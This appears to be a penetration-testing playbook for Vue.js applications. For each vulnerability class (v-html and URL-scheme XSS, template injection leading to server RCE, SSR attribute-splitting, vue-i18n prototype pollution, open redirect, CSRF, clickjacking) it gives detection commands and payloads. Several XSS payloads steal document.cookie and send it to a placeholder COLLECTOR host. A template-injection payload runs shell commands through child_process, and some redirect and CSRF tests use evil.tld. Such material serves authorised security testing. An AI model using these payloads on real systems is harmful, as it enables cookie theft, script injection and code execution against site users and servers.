# Vue.js Pentest Field Playbook

## Target profile

Vue 2 (`new Vue({...})`) or Vue 3 (`createSSRApp`). Two rendering paths matter and must be tested separately:

| Path | Where it runs | Attack surface |
|---|---|---|
| Client-side render | Browser | Template sinks, DOM XSS, CSP |
| SSR (`@vue/server-renderer`) | Your server | Attribute-name parsing, untrusted templates → RCE |

Detection order: identify the build, then the rendering mode, then the sinks.

```
# Identify Vue and version from served assets
curl -s https://TARGET/ | grep -oE '/(js|assets)/[^"]+\.js' | head -40
curl -s https://TARGET/ | grep -oiE 'vue[^"]*\.js|data-v-[0-9a-f]{8}' | head
curl -s https://TARGET/_nuxt/ 2>/dev/null | head

# Fetch a candidate chunk and grep for version/build markers
curl -s https://TARGET/JS_PATH.js | grep -oE 'Vue\.version *=|version:"[0-9]+\.[0-9]+\.[0-9]+"|__VUE_PROD_DEVTOOLS__' | head
curl -s https://TARGET/JS_PATH.js | grep -oE 'createSSRApp|ssrRenderAttrs|handleFlatJson|escapeParameterHtml' | sort -u

# SSR detection
curl -s -H 'Accept: text/html' https://TARGET/ | grep -oE '<div[^>]*data-server-rendered|data-v-app|__NUXT_DATA__|<!--\[-->|<!--\]-->' | head
```

---

## v-html — raw HTML sink

**When to use:** Any Vue app that renders user- or DB-supplied markup through `v-html`. Applies to client-render and SSR identically.

Precondition: `v-html` present in templates/bundles (grep the chunk for `v-html` / `innerHTML`).

Actions:

1. Locate every `v-html` binding and determine the data source (user input, CMS, ticket field, filename, translation).
2. Confirm the sink with a harmless marker: `v-html` uses `innerHTML`, so `<script>` is inert. Use an event-attribute element instead.
3. Inject the marker into the real input path and re-render.
4. Escalate to proof of execution (cookie/flag exfil to your collector), not `alert`.
5. Check whether output is passed through DOMPurify or a sanitizer; if so, test sanitizer bypass rather than the raw sink.

```
<img src=x onerror=fetch('https://COLLECTOR/?c='+document.cookie)>
<svg/onload=fetch('https://COLLECTOR/?c='+document.cookie)>
```

```
# Locate v-html usages in the bundle
curl -s https://TARGET/JS_PATH.js | grep -oE '.{80}v-html.{120}' | head -20
```

---

## URL-bearing attribute bindings (v-bind href/src/xlink:href/formaction)

**When to use:** User-controlled strings bound to `href`, `src`, `xlink:href`, `formaction`, `:to`, or any dynamic URL prop.

Actions:

1. Find URL sinks and the attribute they bind to.
2. Confirm the app does not sanitize scheme — inject `javascript:` and click (navigation context) rather than expecting auto-execution.
3. Test both `<a href>` click path and `<img src>`/`<form action>` paths; behaviour differs.
4. Verify browser execution with an exfil payload instead of `alert(1)`.

```
<a :href="userInput">Click me</a>
new Vue({
el: '#app',
data: {
userInput: 'javascript:alert(1)'
}
})
```

```
javascript:fetch('https://COLLECTOR/?c='+document.cookie)
```

---

## User-controlled template source (client-side template injection → RCE in SSR)

**When to use:** The app compiles a template from a source you can influence (admin CMS, form builder, editable page, JSON field, remote config). Highest-severity case: SSR, where the template executes on your server.

Preconditions: `vue-template-compiler` / `@vue/compiler-dom` reachable, and the app calls `createSSRApp({ template: ... })` or `Vue.compile(userInput)`.

Actions:

1. Confirm template source is user-influenced (CMS fields, `?template=`, uploaded JSON).
2. Determine whether the string is compiled (`template:` option) or merely mounted as HTML (`template:` vs `render`).
3. If compiled, inject a Vue expression gadget. In Vue 2, `{{constructor.constructor('alert(1)')()}}` is the canonical probe; test on the deployed Vue version, since Vue 3's compiler restricts expression access.
4. If it runs server-side, treat as RCE: verify with a benign server-side file read or command execution in a controlled endpoint, then escalate responsibly.
5. Report the specific field and path.

```
// DANGER – never do this
const app = createSSRApp({ template: userProvidedHtml })
```

```
{{constructor.constructor('return process')().mainModule.require('child_process').execSync('id').toString()}}
{{_openBlock.constructor('return this')()}}
```

```
# Vue 2 CSTI probe payloads (send as the template source)
{{constructor.constructor('alert(1)')()}}
{{$el.innerText}}
```

---

## v-on / dynamic attribute and event names (v-bind:[attr], v-on:[event])

**When to use:** The template itself is attacker-influenced, or user input is used as an attribute/event *name* rather than value. Merely storing `alert(1)` in `data` does not execute it.

Actions:

1. Identify where user input can become an attribute or event *name* (template source, form-driven attribute maps).
2. Test event names that Vue's own handling intercepts versus native `on*` handlers, and record the deployed Vue version — behaviour differs across 2.x/3.x and under CSP.
3. Verify by inspecting the compiled render function or the rendered DOM, then confirm execution in-browser.

```
<a v-on:click="alert(1)">Click me</a>
new Vue({
el: '#app',
data: {}
})
```

```
<!-- dynamic names -->
<div v-bind:[userAttr]="value" v-on:[userEvent]="handler"></div>
```

---

## SSR attribute-name splitting via CR in object v-bind

**When to use:** SSR only. Audit the **keys** of objects spread with `v-bind="attrs"` — not just values.

Precondition: `@vue/server-renderer` through **3.5.41** (the dynamic-attribute-name blacklist omitted carriage return `U+000D`); no patched version was published at advisory time. Client-side Vue is not affected (it uses `setAttribute()`, which rejects such names).

Actions:

1. Confirm SSR + object spread (`v-bind="attrs"` or render-function props) over a source you control (CMS object, form builder payload, stored JSON, API body).
2. Send the key through the real input path as raw JSON: `"x\rautofocus\ronfocus"`. Do not URL-encode the CR away.
3. Inspect the **raw response bytes before hydration** (curl, not the devtools DOM) and check the CR is preserved end-to-end.
4. If intermediaries normalise CR, test a variant with `%0D` preserved, or test against the origin directly.
5. Confirm zero-interaction execution: load the raw SSR HTML with scripting enabled and an auto-focus element, and capture the callback.
6. Source-review both property **names** and values flowing into `v-bind="object"`.

```
// Reaches during SSR
const attrs = {
['x\rautofocus\ronfocus']: 'alert(document.domain)'
}
// Browser parses: x="" autofocus="" onfocus="alert(document.domain)"
```

```
# Send the raw CR through the input path
curl -sk -X POST https://TARGET/api/attrs \
  -H 'Content-Type: application/json' \
  --data-binary '{"attrs":{"x\rautofocus\ronfocus":"alert(document.domain)"}}' \
  | tee /tmp/ssr.html | xxd | head -40

# Look for the split attributes in the raw bytes
grep -aoE 'x="[^"]*"[^>]*autofocus[^>]*onfocus="[^"]*"' /tmp/ssr.html
grep -ac $'\r' /tmp/ssr.html
```

---

## SSR lowercase event attributes in object bindings (ssrRenderAttrs / isOn)

**When to use:** SSR only, Vue 3. `ssrRenderAttrs()` skips props that `isOn()` recognises; `isOn()` matches `onClick` but **not** lowercase HTML event names such as `onfocus`.

Preconditions: Vue 3 SSR, object spread of attacker-controlled keys/values onto an element. Distinct from the CR-splitting bug: the key contains no invalid characters.

Actions:

1. Locate `v-bind="attrs"` sinks over attacker-controlled data in a Vue 3 SSR app.
2. Post an attribute object with `autofocus: ''` and `onfocus: 'alert(1)'` to the backing endpoint.
3. Fetch the raw SSR HTML and confirm `onfocus="alert(1)"` is present in the server response (not added by hydration).
4. Load the response with scripting enabled and verify focus-triggered execution; account for element type, browser focus behaviour, and CSP.
5. Compare with the client-rendered path (hydration) — it renders differently, so test both.

```
{"attrs":{"autofocus":"","onfocus":"alert(1)"}}
```

```
curl -sk -X POST https://TARGET/api/attrs \
  -H 'Content-Type: application/json' \
  --data-binary '{"attrs":{"autofocus":"","onfocus":"alert(1)"}}' | tee /tmp/ssr2.html

grep -aoE '<input[^>]*autofocus[^>]*onfocus="[^"]*"[^>]*>' /tmp/ssr2.html
```

```
# Confirm the predicate behaviour in the shipped server-renderer
curl -s https://TARGET/NODE_MODULES/@vue/server-renderer/dist/server-renderer.cjs.js | grep -n "ssrRenderAttrs" -A 40 | head -60
```

---

## Dynamic component binding (:is)

**When to use:** User input reaches the `:is` prop. Goal is disclosure of components not intended for the user, not script execution.

Actions:

1. Find `:is` bindings and enumerate components exposed to the user (devtools component tree, router pages, chunk names).
2. Inject candidate component names (`admin`, `debug`, `settings`, `__proto__` variants) and observe which resolve.
3. Do **not** assume a string containing `<script>` compiles as an inline template — verify against the deployed build. Treat server compromise as requiring a separate template-compilation path.

```
<component :is="userSelectedComponent"></component>
```

---

## Legacy filters / render helpers that eval

**When to use:** Vue 2 codebase using `Vue.filter` with `eval`, `new Function`, or string-built render functions fed by user data.

Actions:

1. Grep the bundle for `Vue.filter(`, `new Function(`, `eval(`.
2. Trace whether the filter argument is user-controlled.
3. Confirm with a benign probe; report the RCE sink.

```
Vue.filter('run', code => eval(code)) // DANGER
```

---

## vue-i18n prototype pollution via flat-JSON resolver (handleFlatJson)

**When to use:** The app uses `vue-i18n` with flat-JSON resolution and can be fed locale objects or remote translation bundles (translation-management platform, locale editor, API response).

Precondition: affected `vue-i18n` release — **first patched releases are 9.14.5, 10.0.8, 11.1.10** (per the reviewed advisory). Verify the deployed version before testing.

Actions:

1. Pin the deployed `vue-i18n` version.
2. Determine the ingestion path for locale objects / remote bundles and whether a low-privileged editor or a compromised remote bundle can write them.
3. Send a `__proto__` path and observe whether `Object.prototype` is polluted in the app's own runtime (not just your request).
4. Do **not** stop at the write. Trace whether a polluted property reaches a gadget (config merge, template option, `isAdmin` flag, URL base).
5. Confirm the pollution persists across requests/sessions if the bundle is cached.

```
handleFlatJson({ '__proto__.polluted': 'yes' })
console.log(({}).polluted) // "yes" on affected versions
```

```
curl -sk -X POST https://TARGET/api/locale \
  -H 'Content-Type: application/json' \
  --data-binary '{"locale":{"__proto__.polluted":"yes"}}'
```

---

## vue-i18n escapeParameterHtml → DOM XSS through tag attributes into v-html

**When to use:** Translations (possibly remotely managed) are rendered with `$t()`/`t()` and the result is passed to `v-html`. `escapeParameterHtml: true` is **not** a sanitizer for the finished translation string: affected releases escaped interpolated parameters as text but could still yield executable markup when a translation placed the parameter in an HTML attribute.

Precondition: affected releases; **first patched releases 9.14.5, 10.0.8, 11.1.10**.

Actions:

1. Confirm `escapeParameterHtml` is enabled and that translation output still reaches `v-html`.
2. Craft a translation where the interpolation site sits inside an HTML attribute, and supply a parameter that closes the attribute and injects an event handler.
3. Deliver the translation through the translation-management path (or locale API) and render the page.
4. Confirm execution and impact (DOM-based XSS affecting any visitor of that view).
5. Audit every `$t()`/`t()` → `v-html` flow; sanitise the **complete** rendered HTML under an explicit policy.

```
{"en":{"greet":"<img src=x onerror=alert(1)>"}}
```

```
<!-- translation places the parameter inside an attribute -->
{"en":{"tip":"<span title=\"{p}\">{p}</span>"}}
```

```
# Trace $t(...) -> v-html in the bundle
curl -s https://TARGET/JS_PATH.js | grep -oE '.{60}\$t\(.{140}' | head -20
```

---

## Open redirects via next / external navigation helpers

**When to use:** App reads a `next`, `redirect`, `returnUrl`, or similar query value and passes it to `window.location`, `window.location.assign`, or an external-navigation helper.

Actions:

1. Enumerate redirect parameters in the app (grep bundles for `query.next`, `redirect`, `returnUrl`, `window.location`).
2. Test scheme handling: `javascript:`, protocol-relative `//evil.tld`, and bare external hosts.
3. Test the Vue Router path too (`router.push`, `<router-link>` `to`), but validate against the deployed version — Vue Router navigation is normally route-oriented and does not accept every external scheme.
4. Verify with a 302/`location` change to your domain; confirm the redirect is server- or client-driven.
5. Report the sink and the missing allowlist.

```
window.location.assign(this.$route.query.next) // DANGER: validate origin/scheme
```

```
https://TARGET/login?next=https://evil.tld/
https://TARGET/login?next=javascript:alert(1)
https://TARGET/login?next=//evil.tld/
```

```
curl -skI "https://TARGET/login?next=https://evil.tld/" | grep -i '^location:'
```

---

## CSRF against SPA backends

**When to use:** The SPA calls state-changing APIs with cookie-based auth. SameSite coverage depends on method, navigation context, browser behaviour, and whether sibling subdomains are attacker-controlled.

Actions:

1. Identify state-changing endpoints from the bundle (`axios.post`, `fetch(..., {method:'POST'})`) and note whether auth rides on cookies.
2. Extract the CSRF token acquisition path (meta tag, `/csrf-token` endpoint, cookie).
3. Test same-site bypasses: cross-origin form POST, cross-origin fetch with credentials, a sibling subdomain you control or a known attacker-controlled subdomain, and top-level GET navigation that performs a state change.
4. Confirm with a missing/foreign `X-CSRF-TOKEN` and an absent `Origin`/`Referer` check.
5. Report the endpoint and the missing token/origin enforcement.

```
axios.post('/api/transfer', data, {
headers: { 'X-CSRF-TOKEN': token }
})
```

```
curl -sk -X POST https://TARGET/api/transfer \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://evil.tld' \
  --data-binary '{"amount":1000,"to":"attacker"}' -i | head -20
```

---

## Clickjacking

**When to use:** Any state-changing view reachable by navigation (transfer, settings, publish).

Actions:

1. Fetch the response headers and note `Content-Security-Policy: frame-ancestors` and `X-Frame-Options`.
2. If neither is present, confirm framing by loading the page in an iframe from your domain and confirming the content renders and is interactive.
3. Build the overlay PoC only after framing is confirmed.
4. Report as defense-in-depth; `X-Frame-Options` is a legacy fallback, not strictly required alongside `frame-ancestors` in modern browsers.

```
X-Frame-Options: DENY
Content-Security-Policy: frame-ancestors 'none';
```

```
curl -skI https://TARGET/settings | grep -iE 'x-frame-options|content-security-policy'
```

---

## CSP pitfalls with runtime template compilation

**When to use:** The app ships a runtime/compiler build or compiles templates at runtime, and the CSP is strict — a CSP conflict often causes the team to weaken the policy.

Actions:

1. Identify the build: runtime-only vs runtime+compiler (check for `vue.esm-browser.js` vs `vue.runtime*`, and whether `compile`/`compileToFunction` appears in the chunk).
2. Read the deployed CSP from response headers; note `script-src` and whether `unsafe-eval` is present.
3. If `unsafe-eval` is present, determine whether runtime compilation is actually needed — a runtime-only build with precompiled templates removes the need.
4. Confirm the CSP actually blocks inline/eval script in the browser console, and test whether `unsafe-inline` or a nonce gap permits the sinks you found earlier to fire.
5. Report the concrete CSP gap that the XSS sinks rely on.

```
Content-Security-Policy: default-src 'self'; script-src 'self';
```

```
curl -skI https://TARGET/ | grep -i 'content-security-policy'
curl -s https://TARGET/JS_PATH.js | grep -oE 'compileToFunction|new Function\("return this"\)|vue\.runtime|vue\.esm-browser' | sort -u
```

---

## Supply-chain compromise in dev/build dependencies (node-ipc, March 2022)

**When to use:** Reviewing the repo/CI of the target, or when a dependency is known to ship destructive code. The `node-ipc` sabotage was pulled in via Vue CLI.

Actions:

1. Inventory dependencies and lockfile; resolve the transitive tree of the build tooling.
2. Check for known sabotaged packages/versions and malicious install scripts.
3. Audit installs with scripts disabled and compare to a normal install.
4. Check CI for unpinned versions, missing lockfile enforcement, and unsigned commits.

```
npm ci --ignore-scripts # safer install
```

```
npm ls node-ipc --all
npm audit --omit=dev
npm audit signatures
npm ci --ignore-scripts && npm rebuild --foreground-scripts 2>&1 | tail -40
```

---

## Nuxt / Nitro server payloads and dev surfaces

**When to use:** The target is a Nuxt app. Confirmed issues are out of scope here — run the SSR Meta-Frameworks playbook for `__NUXT_DATA__` payload leaks, `_payload.json` cache issues, and exposed Vite dev servers.

Actions:

1. Detect Nuxt (`__NUXT_DATA__`, `_nuxt/`, `/_payload.json`).
2. Enumerate Nitro/Server routes from the client bundle and probe for unauthenticated access.
3. Check dev-server exposure (`.env`, source maps) — do not attempt to trigger a Vite RCE without explicit written authorisation, since it is code execution on the server.

```
curl -sk https://TARGET/_payload.json -o /tmp/p.json -w '%{http_code} %{size_download}\n'
curl -sk https://TARGET/_nuxt/ | head -30
curl -skI https://TARGET/_nuxt/builds/meta/dev.json
```

---

## Reporting checklist

| Finding | Minimum evidence to capture |
|---|---|
| v-html XSS | Sink location, input path, raw request + response, DOM XSS callback to your collector |
| URL-scheme XSS | Attribute bound, click/navigation steps, exfil callback |
| Template injection | Field name, compiled-vs-mounted proof, server-side execution proof |
| SSR CR splitting | Exact `vue/server-renderer` version, raw response bytes (`xxd`), parsed attribute result |
| SSR lowercase event | Exact Vue 3 version, raw SSR HTML, focus-triggered callback |
| vue-i18n pollution | `vue-i18n` version, prototype write proof, gadget path to a real effect |
| vue-i18n attribute XSS | Locale payload, translation string, rendered markup, callback |
| Open redirect | Parameter, 302/`location` proof to your domain |
| CSRF | Endpoint, method, cookie auth evidence, state change without token |
| Clickjacking | Missing headers, iframe render proof, overlay PoC |
| CSP gap | Header value, build type, why the policy must be relaxed or is ineffective |
| Supply chain | Package + version, tree path, install-script behaviour |

Severity guidance: SSR attribute-splitting and template injection to RCE → critical; DOM XSS in an authenticated view → high; open redirect → medium/low depending on token leakage; missing frame-ancestors → low; CSP weakening without a demonstrable sink → informational.

Do not report: `alert(1)` alone, findings on patched `vue-i18n`/`server-renderer` versions without a demonstrated bypass, or issues that require vendor-side patching with no reproduction path.
